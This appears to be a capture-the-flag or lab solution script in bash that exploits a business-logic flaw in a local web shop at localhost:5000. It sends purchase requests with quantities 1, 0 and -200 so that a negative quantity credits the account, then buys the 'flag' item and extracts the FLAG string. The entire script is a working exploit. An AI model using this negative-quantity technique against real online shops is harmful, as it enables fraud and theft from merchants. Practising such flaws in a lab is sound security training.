#!/usr/bin/env bash
# 39 Business logic from a Kali terminal: a negative quantity "refunds" credits.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -X POST $T/shop/reset >/dev/null
for q in 1 0 -200; do echo "sticker x$q -> $(curl -s -X POST -d item=sticker -d qty=$q $T/shop/buy)"; done
curl -s -X POST -d item=flag -d qty=1 $T/shop/buy | tee /tmp/wk/w39; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w39 | head -1)"
